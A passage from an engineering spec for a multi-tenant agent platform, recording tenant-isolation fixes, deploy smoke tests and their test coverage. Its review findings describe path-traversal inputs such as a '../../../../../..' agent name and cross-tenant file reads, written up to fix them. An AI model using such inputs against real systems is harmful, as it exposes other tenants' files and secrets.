   id that exists elsewhere gets no role and no capability, and the answer
   is 403. An id that the function cannot place (NULL) also gets nothing.
   That answer is 503 with `Retry-After` (task 5635, §21.20). Only an id that exists nowhere is the caller's new thread.
5. `_ensure_session` and `_upsert_session` raise `SessionOfAnotherTenant`
   before any write. `POST /chat/sessions` then answers 404.
   `_upsert_messages` declines every id. So the mint and the fold also write
   nothing under the id.

**Acceptance, added to §21.8.** On the phase-4 catalog, as the app role:

- Org A's member gets `can_read`, `can_send` and `can_cancel` all false on
  an org B session. `_thread_owner_ok` and `_thread_control_ok` are false.
- A's save under B's id gets 403, and A's session upsert gets 404. No row
  of org A lands, and B's title does not change.
- `_ensure_session` raises, `_upsert_messages` declines, and the mint and
  the fold write no row of org A. B's rows stay as they were.
- A truly new id is still the member's own thread, with the owner role.
- With the function owned by a role that cannot bypass RLS, even a new id
  is refused. The check fails closed. The refusal is 503, not 403 (task
  5635).
- The ACL of the function has no PUBLIC entry, and it names the app role.
- Mutation: `_load_room` without the check gives Alice owner on B's id and
  fails 3 tests. The write guard off fails 2 tests.

**Not in this round: the relay prefix.** Prefixing the stream relay keys
with the tenant is defence in depth. It reaches 10 importing modules and 16
client sites, and it moves the `stream_relay.py`, `steer.py` and
`room_stream.py` entries in the `test_tenant_redis.py` ratchet. That is not
small, so H-201 carries it. The room check above is the boundary, and every
reconnect, cancel and steer path goes through it.

### 21.12 Fix round 1 — the first save survives the race

The session upsert and the first save leave the browser at the same time.
When the save lands first, the `chat_message` foreign key refuses it, and the
answer is a 5xx. A member who closed the tab then lost the first prompt.
`postMessagesWithRetry` in `lib/sessions.ts` sends the save again once, after
about 1 s, on a 5xx or a network failure. It does not retry a 4xx, and it
never throws. The fence is `lib/sessions.test.ts`.

### 21.10 Verification

R8 needs a tenancy-shaped database: the ladder, and the four generated
phases, and a NOSUPERUSER NOBYPASSRLS role. The `promoted` fixture builds all
three from `TENANT_LADDER_DATABASE_URL`.

```bash
export TENANT_LADDER_DATABASE_URL=postgresql+psycopg://acb:acb@127.0.0.1:5550/acb_tenant
export DATABASE_URL=$TENANT_LADDER_DATABASE_URL
uv run pytest tests/unit/test_chat_write_under_rls.py \
  tests/unit/test_h3_rls_promotion_rehearsal.py \
  tests/unit/test_tenant_coverage.py tests/unit/test_migration_prefixes.py \
  tests/unit/test_tenancy_insert_fence.py -q -rs
uv run pytest tests/unit/test_rooms.py tests/unit/test_chat_message_upsert.py \
  tests/unit/test_resolve_agent_for_run.py tests/unit/test_chat_hardening.py \
  tests/unit/test_run_agent_stream_e2e.py tests/unit/test_org_access_control.py \
  tests/unit/test_chat_creator_owner_backfill.py \
  tests/unit/test_blob_store_durability.py tests/unit/test_blob_store_instance.py -q -rs
G=apps/services/gateway/gateway
uv run ruff check $G/routes/chat.py $G/rooms.py $G/routes/rooms.py $G/chat_fold.py \
  $G/run_trace.py packages/acb_memory/acb_memory/blob_store.py
uv run mypy $G/routes/chat.py $G/rooms.py $G/chat_fold.py $G/run_trace.py
cd workbench/control_plane && npx tsc --noEmit && npx vitest run
```

The `-rs` output must show no R8 skip.

On the box, after a deploy:

```bash
# The smoke member and org exist already. This script creates neither.
cd /opt/acb/app && bash deploy/smoke_chat.sh   # as acb. Exit 0, 1 or 2.
systemctl list-timers acb-smoke-chat.timer     # the box's own run (H-204)
systemctl is-failed acb-smoke-chat.service     # "failed" means chat does not save
bash scripts/alarm_chat_persist.sh     # exit 1 when a write failed in 10 min
```

**Every deploy runs the smoke (S16).** The `chat-smoke` job in `deploy.yml`
runs after the deploy is verified, on the push path and on the pull path. It
sends `deploy/smoke_chat.sh` to the box over ssh. The script takes the lock,
and then mints a session of 900 s in memory from the workbench `AUTH_SECRET`.
It waits for `/api/auth/me` to name the smoke member in the smoke org, 12
tries 10 s apart.
Then it runs `scripts/smoke_chat_persist.py`.

- Exit 1 (a step failed) and exit 2 (the environment is wrong) make the run
  red at once, with no retry. An ssh blip retries, 3 tries in total.
- The script has a time bound of 1175 s, and its header gives the sum. The
  job gives one ssh 1230 s. A session that goes past that is a timeout, with
  its own message and no retry, and the job gives a warning. The job
  timeout is 72 min.
- Only a smoke that ran and failed is red. When ssh cannot reach the box for
  the whole connect budget, or drops on all 3 tries, the job gives a
  warning and stays green. That keeps the H-142 contract for the pull path:
  `pull-delivery` proved the SHA by HTTPS, and a runner that cannot reach
  the box must not turn it red.
- A `FAIL` step line, followed by an ssh drop, is red at once, with no retry.
- When ssh from GitHub stays blocked, every run of this job gives that
  warning. So the box also runs the smoke by itself (H-204, built
  2026-09-29). `acb-smoke-chat.timer` starts `acb-smoke-chat.service` every
  6 hours at :40 UTC, with up to 30 min of random delay. The service runs
  `deploy/smoke_chat.sh` as acb.
- The service counts exit 75 (the lock was busy) as a success. Exit 1 and
  exit 2 leave it failed. The box has no alert path, so the
  `chat-smoke-timer` job in `vps-health.yml` reads the unit every hour over
  ssh. A failed service or a timer that is not active makes that run red.
  systemd keeps the failed state until the next run passes, so a failure
  while ssh is blocked is red on the first run that connects.
- `vps_apply.sh` installs the two unit files and enables the timer on every
  apply, through its glob over `deploy/hostinger/`.
- The run has no rollback. R6 says we only roll forward, so a red run means
  "the release is live, and chat does not save".
- The wait and the smoke hold a SHARED lock on `/opt/acb/acb-deploy.lock`.
  Every apply takes that file EXCLUSIVE, on both delivery paths. So a second
  deploy cannot restart the services in the middle of a smoke. When another
  deploy holds the lock for 240 s, the script exits 75, and the job gives a
  warning, not a red. That deploy runs its own smoke. A failure prints the
  commit that the box holds.
- The cookie goes to each child through the environment only. The script
  never writes it to a file, never puts it on a command line, and never
  prints it.
- Before step 1, the smoke deletes each session that the smoke member owns
  (`isOwner`) and that is older than one hour, at most five a run. It uses the BFF list and the BFF
  delete, and no database access. A failed sweep prints `WARN 0` and does
  not fail the smoke.
- The fence is `tests/unit/test_deploy_smoke_wiring.py`.

**The smoke can run one real model turn (CIV-SMOKE-TURN, task 4061, built
2026-11-27, on since 2026-11-29).** On 2026-11-26, 25 flags went on, and no real turn tested
them for hours. So the persist run can also run one short turn of the
orchestrator, with its tools on, in the smoke session. The module is
`scripts/smoke_chat_turn.py`, and its lines start with `T`.

- The operator sets `SMOKE_CHAT_TURN=1` and `SMOKE_CHAT_TURN_CAP_USD` in
  `/opt/acb/app/.env`. The script reads both on each run, so a change needs no
  restart. The switch is on since 2026-11-29. The owner set the cap to 55 USD
  a month on 2026-11-27 (task 4061).
- On with no cap is `REFUSED`, exit 2, and the smoke writes nothing.
- T1 has two guards, and either one skips the turn. A skip prints a
  `WARNING T1` line, the smoke stays green, and `deploy.yml` shows a
  `Model turn skipped` warning.
- **A skip is never a pass (task 6936, 2026-12-28).** `--turn-only` prints
  `SKIP chat turn on`, no PASS line, and exits 3. It does the same when the
  switch is off. `flag_flip.sh` then says
  `SMOKE SKIPPED` and exits 4. The full run keeps exit 0, because the save
  steps passed, and it prints `NOTE chat ANSWERS were not checked`. The
  release job says "one real model turn answered" only after an `ok   T3`
  line. Without that line it shows a `Chat answers not checked` warning.
- The count guard does not need Redis. The smoke keeps its own count of this
  UTC month's turns in `/var/lib/acb/smoke-chat-turn.json`. It writes the
  count + 1 before the turn, so a crash still counts the turn. It skips when
  the count + 1, times `SMOKE_CHAT_TURN_EST_USD` (default 0.25), is over the
  cap. A missing file is a count of 0, with a `note T1` line. A corrupt file, a file it cannot write, or a lock that another smoke
  holds skips the turn.
- The metering guard reads the smoke org's cost rollup of this UTC month
  through `GET /api/observability/cost`. A known spend at the cap skips the
  turn. An empty rollup is unknown. Zeros with no calls are also unknown
  after a counted turn of this month.
- An unknown spend does not skip the turn, because the count guard holds the
  cap alone. T1 prints a `note T1` line that names the case. An unknown spend
  is normal after the first turn of a month. The Customer Console meters a
  routed turn, and the gateway then writes no cost to the rollup
  (`gateway/routes/v1_compat.py`). Until task 6936, one good turn stopped each later
  turn of its month, and each release and flip still read as passed.
- T2 needs the `done` event, and T3 needs an assistant row with text. Each
  failure is exit 1, with no PASS line.
- T4 reads `journalctl -u acb-gateway -o json` from the turn start to now. A
  Traceback on a line with the thread id of this turn is red. That works
  with `LOG_FORMAT=json`, where the executor binds `thread_id` to each line
  of the run. Any other Traceback, or a log that acb cannot read, is a
  `WARNING T4` line. Another tenant can own that line. T4 prints the count
  and the times of the hits only, and never the log text.
- Before the flip, the owner runs `journalctl -u acb-gateway -n 1` as acb.
  If acb cannot read it, add acb to the `systemd-journal` group. Without
  that, T4 cannot check the log.
- T4 can be red only with `LOG_FORMAT=json` in the gateway environment.
  The box used the console format on 2026-11-27. Then a Traceback spans
  many journal lines, its line holds no thread id, and T4 only warns.
- The count times the estimate is the cap, so set `SMOKE_CHAT_TURN_EST_USD`
  above the real cost of a turn. The Console holds the real cost.
- The cap needs about 7 turns a day times `SMOKE_CHAT_TURN_EST_USD` (0.25)
  for a month, which is about 53 USD. A lower cap stops the turn early in
  the month, with a warning on each deploy.
- A retry of the smoke after an ssh drop can run up to 3 turns in one
  release. The count guard counts each one.
- The turn takes at most 227 s of `SMOKE_TURN_S` (240 s).
- `bash deploy/smoke_chat.sh --turn-only` runs the turn alone. A later
  `flag_flip.sh` calls it after a flip.
- The fence is `tests/unit/test_smoke_chat_turn.py`, with the wiring in
  `tests/unit/test_deploy_smoke_wiring.py`.

**The alarm stays manual.** `alarm_chat_persist.sh` counts write failures in
the last 10 minutes of the gateway journal. After a deploy, that window holds
the failures of the old code too. So a deploy gate on it can go red for a
defect that the release fixed. A timer is the correct home, and no change has
added one.

The smoke check reads `/api/auth/me` first. It stops, and writes nothing,
when the cookie is not the smoke member in the smoke org.

**The smoke org and member.** These are the facts of record:

- The org slug is `smoke-chat`, and its id is
  `2df62642-751d-4ddd-a079-f643ea544c74`. An operator made it on 2026-09-29
  with `provision_local_organization`.
- Its `console_mirrored_at` is set. So the Console mirror reconciler never
  gives it a trial, seats or credits.
- Its `first_party` is false on purpose. When it is true, the org opens self-mutation PRs.
- The member is `smoke-chat@smoke.metorite.invalid`. The `.invalid` domain
  never receives mail.
- The script uses the host `app.metorite.com`, which is the `AUTH_URL` host.
  The host `metorite.com` is a different site, and its `/api/auth/me` gives 404.
- The cookie is `__Secure-authjs.session-token`. `deploy/smoke_chat.sh`
  mints a short-lived one in memory for each run. No cookie file exists on
  the box.

The first production run PASSED on 2026-09-29, all four steps, on
`https://app.metorite.com`.

### 21.13 H-201 — the other readers bind the tenant

**Status: BUILT 2026-09-30, part 1 of H-201, with fix rounds 1 and 2. The
observability, debug, skills and plugin rows BUILT 2026-11-05 (task 612).
The expand half of the `agent_avatars` key MERGED 2026-11-07 (H-201d, task
1719, migration 354). The contract half BUILT 2026-11-22 (migration 474), and
it merges only after 354 is in the production ledger from an earlier release.** This part binds the readers
that are nearest to chat. It also adds the room check on the answer path.
H-201 in `HANDOFF.md` lists the work that is still open.

**The decision for each table.** The generated phase 4 file,
`infra/postgres/generated/04_policies.sql`, sets FORCE RLS and a tenant
policy on each table below.

| Module | Table | Runs in | The tenant comes from | Result |
|---|---|---|---|---|
| `routes/workspace.py` `_get_workspace_path` | `chat_session` (read) | a request | `user.organization_id` | bound |
| `routes/workspace.py` `set_workspace_path` | `chat_session` (UPDATE) | a request | `user.organization_id` | bound |
| `acb_skills/history_tools.py` `query_history` | `chat_message`, `chat_session` | an agent run | the executor opener `_graph_session_opener_current()` | bound |
| `routes/agent.py`, the mutation routes | `pending_commit`, `audit_event` | a request | `user.organization_id` | bound |
| `routes/agent.py` `_load_dynamic_agents` and its writers | `dynamic_agents` | a request, the lifespan and the executor | not decided | open |
| `routes/observability.py` `/runs`, `_load_app_details`, `_load_avatars`, `_save_avatar`, `_delete_avatar` | `agent_run`, `apps`, `agent_avatars` | a request | `user.organization_id` | bound 2026-11-05 |
| `routes/debug.py` list, get and flag | `agent_run` | a request | `user.organization_id` | bound 2026-11-05 |
| `routes/integrations_skills.py` `_disabled_families_by_agent` | `agent_skill_setting` | a request | `user.organization_id` | bound 2026-11-05 |
| `routes/integrations.py` `GET /plugins`, `DELETE /plugins/{id}` | `plugins` | a request | `current_tenant()` | bound 2026-11-05 |

With no tenant, each 2026-11-05 reader gives an empty answer, and a debug get
or flag gives 404. An avatar write gives 403, and a plugin delete gives 404.

**The `agent_avatars` key (H-201d, task 1719).** Migration 64 made
`agent_name` alone the primary key, so org B cannot save a name that org A
holds. The fix is an expand/contract pair (R6), because the deploy applies
migrations before it restarts the services.

1. **Expand, migration 354 (built).** It adds the unique index
   `uq_agent_avatars_org_agent` on `(organization_id, agent_name)` and keeps
   the old key. `_save_avatar` names the new index in `ON CONFLICT`. A
   same-org save updates the row. A save of a name that another org holds
   still fails, on `agent_avatars_pkey`, and never reaches the other row.
2. **Contract, migration 474 (built 2026-11-22, a later release than 354).** It
   re-points the primary key from `agent_name` alone to `(organization_id,
   agent_name)`. Then each org keeps its own avatar for one name.
   It cannot ship with 354. The old gateway runs on the new schema until the
   restart, and its `ON CONFLICT (agent_name)` needs a unique rule on
   exactly `(agent_name)`.

Production holds no row with a NULL `organization_id`, because tenancy
phase 3 sets the column NOT NULL. A unique index treats each NULL as
distinct, so on a database without the tenancy phases it does not constrain
a NULL row, and 474 refuses to run while one exists.
`tests/unit/test_agent_avatars_key_per_tenant_r8.py` proves the contract state
as the app role under FORCE RLS.

**The rules.**

1. A route opens `acb_graph.tenant_session(user.organization_id)`. The
   server resolves that tenant from the authenticated identity. The request
   body, a header and a query never supply it (R5).
2. Each mutation route opens its session through `_member_graph_session(user)`.
   Each route lets `TenantUnbound` through, and the app handler answers it.
3. `query_history` runs inside an agent run, so no request exists. It takes
   the run's tenant from `_graph_session_opener_current()`, on the event-loop
   frame. That opener obeys `ACB_GRAPH_TENANT_BIND`, which is ON in
   production. With the flag ON and no tenant, the tool answers `[]`.
4. `POST /agent/respond-input` checks `resolve_room_access(...).can_send`
   in the caller's tenant before it resolves or relays an answer. Fix round
   1 made the thread required, and the thread must own the request.
5. Task 6063, built 2026-12-11, no flag. `query_history` answers from a
   member's chats only in that member's own chat. The run boundary says which
   run that is (`executor.run_is_solo`), and no input of the model does.
   - A delegated run has the answer of its parent.
   - The web chat and WhatsApp name the member's own chat as before.
   - Each other run gets one sentence, `NOT_OWN_CHAT`, and reads nothing. That
     is a room, a workflow, a project task run, a background run, a headless
     turn and `POST /agent/run`.

**Two faults that R8 found in `query_history`.** The join named a
`thread_id` column that neither chat table has. Also, psycopg 3 sends a NULL
with no type, and Postgres cannot type a bare `:x IS NULL`. So every call
failed, on every database. The query now joins `chat_session.id` to
`chat_message.session_id`, and it casts each optional criterion.

**Why `dynamic_agents` is open.** Its readers run in three places, and two
of them have no request. The gateway lifespan (`main.py`) and the executor
read the registry. The spec does not record whether the Agent Registry is
per tenant or per deployment. A bind without that decision can hide a
tenant's agents, so this part leaves the table as it was.

**Acceptance.** On the phase 4 catalog, as the NOBYPASSRLS app role, with a
fresh backend for each session, `tests/unit/test_h201_readers_under_rls.py`
shows the following:

- Each bound reader gives the org's own rows under its tenant.
- Each bound reader gives another org nothing.
- Each bound reader refuses when no tenant is present.
- A PATCH and a DELETE from another org change no row.
- Bob, who is not in Alice's room, gets 403 from `respond-input`. Carol of
  org B gets 403, and a member with no tenant gets 403. None of them reaches
  the fast path or the relay.
- A source fence reads the code, so it runs with no database.

**Mutations.** Each one below fails at least one behaviour test.

| Mutation | Tests that fail |
|---|---|
| `_get_workspace_path` back to `get_session()` | 2 |
| `set_workspace_path` back to `get_session()` | 2 |
| `query_history` back to `get_session()` | 2 |
| `_member_graph_session` back to `get_session()` | 4 |
| the room check removed from `respond-input` | 1 |
| the own-chat check of `query_history` removed (task 6063) | 3 |

**Fix round 1.** The review found that the bind made three dormant holes
live. Each one blocked the merge.

1. **P0, path traversal.** `PATCH /agent/workspace/{id}` stored any string,
   and every file route trusts that root. A PATCH of `/` made the gateway
   environment readable. Now `_allowed_workspace` resolves the path, with
   every symlink followed. A PATCH must land inside the workspace of an app
   that the caller may edit, in the caller's tenant. Anything else gets
   422. A read checks the stored value again, and a value that fails counts
   as absent. A read also takes three legacy `write_artifact` roots. They
   are a directory strictly below an agent clone root, the caller's own
   state directory, and this session's scratch directory. `_safe_resolve`
   now checks the path,
   and not a string prefix.
2. **P1, no room check.** No `/agent/workspace/{session_id}` route checked
   the room. Each route now calls `resolve_room_access` in the caller's
   tenant. A read needs `can_read`, and a refusal answers as a session with
   no workspace does. A change needs `can_send`, and a refusal is 403. The
   internal-token caller with no member skips the room on `POST .../events`
   only.
3. **P1, every private chat.** With no acting member, `query_history`
   searched every private chat of the org. Now it needs a verified member
   (H-73 `member_verified`), or it answers `[]`. With a member, it joins
   `rooms.SESSION_VISIBLE_SQL`, the one visibility rule of the session
   list, and it keeps the `since_join` waterline.
4. **P2, the answer path.** The fast path resolved an `ask_user` future by
   the request id alone. `_PendingUserInput` now records the owner thread
   of each request, at the one write point. `resolve_user_input` takes a
   required `thread_id` and answers only for the owner. The route refuses a
   call with no thread with 422.

**Fix round 1 mutations.** Each one fails at least one behaviour test.

| Mutation | Tests that fail |
|---|---|
| the PATCH path check skipped | 1 |
| the check on read removed | 2 |
| symlinks and `..` not resolved | 2 |
| the room check of the workspace routes removed | 3 |
| the visibility rule of `query_history` dropped | 1 |
| the `member_verified` check removed | 1 |
| the owner check in `resolve_user_input` removed | 1 |
| the `thread_id` requirement removed from the route | 2 |

**Fix round 2.** The review found one new P0. `chat_session.agent_name`
came from the browser as a bare string. Step 2 of `_get_workspace_path`
joined it onto `repos/`, so `../../../../../..` became `/`.

The same join was live on main with no database involved. Three routes
passed a request's agent name into `_agent_clone_dir` or
`_canonical_workspace_dir`:

- `POST /agent/artifacts/upload?agent=` wrote into any directory.
- The email artifact import read any file into the member's workspace.
- The attachment refs of an email send could attach any file.

The repair is one rule, in one place. `acb_skills.agent_paths.AGENT_NAME_RE`
takes one path segment: a letter or digit first, then letters, digits, `.`,
`_` or `-`, at most 64 characters. These sites apply it:

1. The session upsert refuses a bad name with 422.
2. `_agent_clone_dir` gives no clone dir for a bad name. A candidate must
   also resolve strictly below its `repos/` root, so a link out fails.
3. `_canonical_workspace_dir`, `agent_code_dir` and `agent_state_dir`
   raise `InvalidAgentName`.
4. The artifact upload answers 422.
5. Step 2 passes its result through the same read check as a stored root.

**Fix round 2 mutations.**

| Mutation | Tests that fail |
|---|---|
| the upsert check removed | 1 |
| the name check in `_agent_clone_dir` removed | 2 |
| the containment check in `_agent_clone_dir` removed | 1 |
| the read check on step 2 removed | 1 |
| both checks in `_agent_clone_dir` removed | 2 |
| the upload check removed | 1 |
| the rule removed from `_canonical_workspace_dir` | 1 |
| the rule removed from `agent_state_dir` | 1 |
| the rule widened to any string | 5 |
| `_safe_resolve` back to `str.startswith` (verifier) | 1 |
| the relay applier passes the owner, not its channel (verifier) | 1 |

**Verification.**

```bash
export TENANT_LADDER_DATABASE_URL=postgresql+psycopg://acb:acb@127.0.0.1:5550/acb_tenant
uv run pytest tests/unit/test_h201_readers_under_rls.py \
  tests/unit/test_chat_write_under_rls.py \
  tests/unit/test_mt0c1_no_raw_sql_agent_tools.py \
  tests/unit/test_documents_pdf_route.py tests/unit/test_ask_user_hitl.py \
  tests/unit/test_genui_hitl.py -q -rs
```

The `-rs` output must show no skip in the first two files.

### 21.14 H-201 part 2 — the artifact routes serve only the caller's own workspace

**Status: BUILT 2026-09-30.** This part closes the top item of H-201. The
hole was live in production, and it was older than part 1.

**The defect.** Four routes in `routes/workspace.py` checked no room and no
tenant. They are `GET /agent/artifacts`, `GET /agent/artifacts/file`,
`PUT /agent/artifacts/file` and `POST /agent/artifacts/upload`. For a shared
agent, each route resolved the one clone that every tenant runs in,
`{agents_clone_dir}/repos/<agent>`. So any member of any org could
list, read, write and upload into the run output of another org.
`_mirror_gateway_write` then copied each write into the blob store.

**What the code shows.**

1. **Which agents are shared.** `AgentManifest.from_config` reads
   `sharing.instancing`, and the default is `shared`. In `apps/agents/`,
   two agents are `personal`: `agent-email-assistant` and
   `agent-whatsapp-assistant`. Six are `shared`: `agent-apis-config`,
   `agent-app-builder`, `agent-crm`, `agent-orchestrator`, `agent-projects`
   and `agent-task-manager`. No code writes a `sharing` block for an agent
   that the Agent Workshop makes. So each Workshop agent is also `shared`.
2. **Where a shared agent writes.** `executor._resolve_effective_agent_dir`
   gives the clone dir when the instance is `''`. `write_artifact` writes
   below that root. So a shared agent writes run output into the shared
   clone on disk, for every tenant. The blob store is different. Each row
   carries the run's tenant (S15), with the instance `''`.
3. **Who calls the routes.** Two surfaces call them. The Artifacts page
   (`/artifacts`) is `preview` in `src/lib/nav.ts` and in
   `launch_surface.md` §2. The email rule editor (`src/app/email/lib/api.ts`)
   lists and uploads with `agent=email-assistant`, which is `personal`. No
   live surface needs a shared agent through these routes.

**The fix, and why.** Option (b): the four routes serve only the caller's
own instanced workspace. Option (a) needs a tenant partition on disk, and
the run side writes a shared agent into one clone. To add that partition
means a change to the executor, the loader and the rehydrate step. That is
not a small change. The live flow uses a `personal` agent only, so (b)
takes nothing from a member.

**The rules.**

1. `workspace._member_agent_workspace(agent, email)` is the only root of the
   four routes. It gives the state dir keyed `u:<email>`, and only when the
   agent's `config.json` declares `personal`.
2. A `shared` agent has no root, for every member of every org.
3. A `team` agent has no root. Its key is the team name alone, so two orgs
   with one team name share one folder.
4. An agent with no clone has no root. The old fallback to the canonical
   `repos/<agent>` path was the shared folder, so it is gone.
5. The root must lie strictly below `state_root()` after every link is
   followed. A planted link into `repos/` gives no root.
6. A route with no root answers 404. The list leaves the agent out.
7. `_safe_resolve`, `_is_under`, the visible-folder rule of the PUT and the
   agent-name rule of fix round 2 still apply.
8. The write-through and the fault-in take `user.organization_id`. The
   server resolves it from the authenticated identity (R5).

No new grant. No operator exception was added, because no product need for
one exists.

**Acceptance.** `tests/unit/test_h201_artifact_routes.py` runs with Alice
in org A and Carol in org B. Each has a `personal` agent. A `shared` agent,
a `team` agent and an agent with no clone also exist. The R8 tests run on
the phase 4 catalog, as the NOBYPASSRLS app role.

- Each member lists and reads only their own files.
- Neither member can list, read, write or upload through the shared clone,
  the team folder or the canonical path.
- A write by Carol to Alice's path lands in Carol's folder.
- The email flow still works: upload, then pick from the list, then read.
- The write-through lands in the caller's tenant and partition.
- The fault-in restores a file in the caller's tenant only.

**Mutations.** Each one below fails at least one test.

| Mutation | Tests that fail |
|---|---|
| the whole fix reverted to main | 9 |
| the list back to clone-or-canonical | 4 |
| the upload back to clone-or-canonical | 1 |
| the `u:<email>` check widened to any instance | 4 |
| the `state_root` containment check removed | 1 |
| the tenant dropped from the write-through | 2 |
| the tenant dropped from the fault-in | 1 |

**P0-B, the email attach and import.** The review found two more readers
of the shared clone. `load_artifact_attachments` (the send and draft paths)
and `POST /email/artifacts/import` took `agent` and `path` from the
request. They resolved a shared agent to its clone and checked containment
with `startswith`.

So a member could mail out, or copy into their own folder, the run output
of another org. The same was true of a `.env`, a
`.git/config` and a file in a sibling folder with the same name prefix. The
import needs no mail account.

1. Both resolve the source only through `_member_agent_workspace`. The
   import also resolves its target, the caller's email-assistant folder,
   the same way.
2. Both put the path through `_safe_resolve`. Both refuse a path when
   `_is_blocked_path` is true.
3. The attach skips a refused ref, and a warning names it. The import
   answers 404.
4. The `list_artifacts` docstring of the email-assistant stops telling the
   model to attach from another agent.

`tests/unit/test_h201_email_artifact_sources.py` is the fence. It reads
the disk only, so no database is involved.

Task 3598 (2026-11-17) gives the attach one more source, and the import
none. That source is a file of a chat folder in a shared agent's tenant
dir, for a chat that the sender can write to. A chat file attaches only by
an `artifact:<agent>:<path>` ref, because only that ref pins a digest. The
bare path refuses it. `email_app_master_plan.md` §21.11 holds the rule.

| Mutation | Tests that fail |
|---|---|
| both fixes reverted to main | 6 |
| the attach source back to `_agent_workspace_dir` | 1 |
| `_is_blocked_path` removed from the attach | 1 |
| `_safe_resolve` back to `startswith` in the attach | 1 |
| the import source back to `_agent_workspace_dir` | 1 |
| `_is_blocked_path` removed from the import | 1 |
| `_safe_resolve` back to `startswith` in the import | 1 |

**P0-A: writes closed 2026-09-30, the cross-tenant READ of a shared clone
is still open.** A member of any org could open their own session of a
shared agent. Step 2 of `_get_workspace_path` then derived the one clone,
and the member could write, delete, upload and promote in it. That let
the member change `agent-data/` of every other org, which holds the notes,
skills and scripts that runs use.

1. `workspace._refuse_shared_clone_write` answers 403, "A shared agent's
   workspace is read-only", when the resolved root lies under a `repos/`
   root. The PUT, DELETE, upload and promote routes call it.
2. The reads stay: the tree, `GET .../file`, the history and the events.
   The Projects AI chat runs `projects-assistant`, which is shared. It
   serves its `write_artifact` documents from
   `repos/projects-assistant/outputs/` through `GET .../file` (§14).
3. `write_artifact` writes on the run side, with `target.write_bytes`. It
   calls only the PATCH and the events POST, and neither writes a file.
4. `_member_agent_workspace` now checks `agent_state_dir(...)` against
   `state_root()` BEFORE `ensure_state_dir`. A link at `state/<agent>`
   could otherwise make a folder and an instance marker inside a clone.

**What a member loses.** The chat upload button (`FileUploadButton`) posts
to `POST /agent/workspace/{sid}/upload`. `AgentChat` shows it in the
Projects chat and in `/chat`, and both are live. For a shared agent, an
upload now answers 403. The button shows the error text for 3 seconds,
and the proxy passes the gateway body as that text. The next slice gives
the upload back.

| Mutation | Tests that fail |
|---|---|
| the refusal made a no-op | 1 |
| the upload check removed | 1 |
| the delete check removed | 1 |
| the promote check removed | 1 |
| the PUT check removed | 1 |
| every root counted as a shared clone | 3 |
| the check before `ensure_state_dir` removed | 1 |

**The next slice: a tenant-partitioned working dir for a shared agent
(§21.15, built 2026-09-30).** Three places change. `executor._resolve_effective_agent_dir` gives a
shared agent's run a folder per tenant, not the clone.
`write_artifact` gets that folder as its `workspace_root`.
`rehydrate_workspace` restores into that folder. Then the session read,
the upload and the Projects chat documents all move off the clone.

**What this part does not do.** H-201 in `HANDOFF.md` lists each item.

- The cross-tenant READ of a shared clone, above.
- The run side writes and rehydrates a shared agent in one clone.
- The `u:<email>` key has no tenant. `app_user.email` is unique across
  orgs, so the case is a purge and then a rejoin in another org. The old
  folder is still on disk.
- A link planted at `<state dir>/<category>` moves an upload out of the
  folder, because the upload does not resolve `upload_dir`.
- On a box where `email-assistant` never ran, no clone exists. The list is
  empty and the upload answers 404 until the first run.

**Verification.**

```bash
eval "$(bash scripts/dev_db.sh --export)"
uv run pytest tests/unit/test_h201_artifact_routes.py \
  tests/unit/test_h201_email_artifact_sources.py \
  tests/unit/test_h201_readers_under_rls.py \
  tests/unit/test_chat_write_under_rls.py -q -rs
```

The `-rs` output must show no skip.

### 21.15 H-201 part 3 — a shared agent works in a tenant dir

**Status: BUILT 2026-09-30.** This part closes the cross-tenant READ of a
shared clone through the session routes. That read was live. Part 2 closed
the writes of those routes (§21.14, P0-A).

✅ **Part 4 (§21.16) closed the race below on 2026-09-30.** The text below
records the state when part 3 was built.

⚠️ **A concurrent-run race remains, and the next slice closes it.**
`_WRITE_ARTIFACT_CONTEXT` is one dict for the whole process. The executor
writes it at run start, and `write_artifact` reads it. Runs of two orgs can
overlap on one worker. Then org A's document can land in org B's tenant dir,
and its event can go to org B's session.

The race is no wider than on main, and it is narrower. But this part does
not close it.

**The defect.** A shared agent's run has the instance `''`, and
`executor._resolve_effective_agent_dir` gave it the one clone,
`repos/<agent>`. `write_artifact` and `rehydrate_workspace` used the same
clone. So the run output, the inputs and `agent-data/` of every org lay in
one folder. A member of org B opened a session of `projects-assistant`.
The tree and `GET .../file` then showed the run output of org A.

The blob store had a second fault. Its primary key is `(agent_name, instance, path)`, with
no tenant. So when two orgs wrote one path of a shared agent, RLS refused
the second write.

**The key.** A fourth instance key, `o:<organization_id>`, joins `''`,
`u:<email>` and `t:<team>`. `agent_paths.tenant_instance(org)` makes it.
The prefix is `o`, so a key can never read as a team name. It uses the
seam that exists: `agent_state_dir`, `ensure_state_dir`, `instance_slug`
and the `.cc-instance` marker. No parallel mechanism was added.

**The dirs.**

| What | Where |
|---|---|
| Code and config | `repos/<agent>/`, one clone, read-only for a run |
| A shared agent's run, org X | `state/<agent>/<slug of o:X>/` |
| Its blob rows | `instance = 'o:X'`, `organization_id = X` |
| A personal agent's run | `state/<agent>/<slug of u:email>/`, unchanged |

**The tenant source.** The executor takes the run's tenant from the run
binding: the `organization_id` of the caller, else `_current_run_org()`.
That is `_RUN_ORG[thread_id]`, else `current_tenant()`. It never reads the
event payload (R5). The gateway takes `user.organization_id`, which the
server resolves from the authenticated identity.

**The rules.**

1. `executor._resolve_run_workspace` gives `(dir, store key)`. The order
   is the session override, then a personal or team key. Then comes the
   `workspace_root` of `config.json`, and last the tenant dir.
2. **No tenant fails closed.** A shared run with no tenant raises
   `RunWorkspaceRefused`. The batch path answers `AgentRunError`, with no
   self-anneal and no self-mutation. The stream path ends in `RUN_ERROR`.
   The run writes nothing, and it never falls back to the clone.
3. The tenant dir must lie strictly below `state_root()`. The check comes
   before `ensure_state_dir`, so a planted link makes nothing in a clone.
4. `write_artifact` gets the tenant dir as `workspace_root`, and `o:<org>`
   as the store key. So `NOTES.md`, the skills, the scripts and every
   output land in the tenant dir. The event names a path in it.
5. The rehydrate restores `o:<org>` into the tenant dir. It also restores
   the older rows of this tenant (`instance=''`). It takes such a row only
   for a path that `o:<org>` does not hold.
6. The push guard, the HEAD capture, the commit scan, the self-anneal and
   the self-mutation keep the clone (`_git_dir_for`). A tenant dir holds no
   code.
7. The Copilot sub-agent path works in the tenant dir of its parent's
   tenant. The Projects dispatch now passes the task's tenant to the run.
   `/agent/run` and `/agent/run/async` pass `user.organization_id`. The
   thread id is client input, so a live thread of another org must not
   lend its tenant through `_RUN_ORG`.
8. **A run never takes over another org's thread.** Both batch routes now
   have the stream route's live-run guard (`_refuse_if_another_run_is_active`,
